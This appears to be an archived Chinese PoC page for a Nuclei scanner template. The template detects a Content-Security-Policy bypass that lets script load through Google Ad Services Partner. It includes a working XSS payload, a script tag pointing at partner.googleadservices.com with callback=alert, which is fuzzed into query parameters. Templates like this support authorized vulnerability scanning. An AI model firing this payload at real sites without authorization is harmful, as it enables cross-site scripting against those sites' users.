---
title: 'googleadservices-partner-csp-bypass: Content-Security-Policy Bypass - Google Ad Services Partner'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Google Ad Services Partner
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleadservices-partner-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/zlEffQgsdlvLruDeYfZB5J8J3nE0050CRdOm0DFABNmrYv-KaDYxBskjWR8E-0tz55WMbCmf2iXwzMcCoFyHKI0WmxLklVYAoUipMSQ7WUW92UZ3St1Dobmr7fFRInVp7L3f3rhfbQ
references:
- https://s4e.io/tools/google-ad-services-partner-content-security-policy-bypass-scanner
- https://stackoverflow.com/questions/34361383/google-adwords-csp-content-security-policy-img-src
- https://developers.google.com/tag-platform/security/guides/csp
- https://csper.io/blog/csp-and-redirects
- https://uper.pl/en/blog/csp-google-services/
- https://medium.com/perimeterx/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp-5f91eb3b880
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
---

# googleadservices-partner-csp-bypass: Content-Security-Policy Bypass - Google Ad Services Partner

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zlEffQgsdlvLruDeYfZB5J8J3nE0050CRdOm0DFABNmrYv-KaDYxBskjWR8E-0tz55WMbCmf2iXwzMcCoFyHKI0WmxLklVYAoUipMSQ7WUW92UZ3St1Dobmr7fFRInVp7L3f3rhfbQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Google Ad Services Partner
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: googleadservices-partner-csp-bypass

info:
  name: Content-Security-Policy Bypass - Google Ad Services Partner
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,googleadservices-partner,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "googleadservices.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: googleadservices_partner_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://partner.googleadservices.com/gampad/cookie.js?domain=x&callback=alert&client=ca-pub-3374367632700222"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "googleadservices_partner_csp_xss == true"
# digest: 4a0a00473045022100f9af375259611d62dcd63501b3e721acc1bdd8f00d18ca862c49b379b8c143570220040622e7096b1a339cf4d2998e0979e80ea89b3b5c818dc3f79132a169447f44:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_googleadservices-partner-csp-bypass-content-security-policy-bypass-google-ad-services-part.yaml`](../../pocs/2025/2025_googleadservices-partner-csp-bypass-content-security-policy-bypass-google-ad-services-part.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/googleadservices-partner-csp-bypass.yaml
- https://s4e.io/tools/google-ad-services-partner-content-security-policy-bypass-scanner
- https://stackoverflow.com/questions/34361383/google-adwords-csp-content-security-policy-img-src
- https://developers.google.com/tag-platform/security/guides/csp
- https://csper.io/blog/csp-and-redirects
- https://uper.pl/en/blog/csp-google-services/
- https://medium.com/perimeterx/exfiltrating-users-private-data-using-google-analytics-to-bypass-csp-5f91eb3b880
- https://raxis.com/blog/bypassing-waf-and-csp-with-google-tag-manager/
- https://www.cobalt.io/blog/csp-and-bypasses
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://blog.deepsec.net/bypassing-csp-via-ajax-googleapis-com-dawid-czagan/
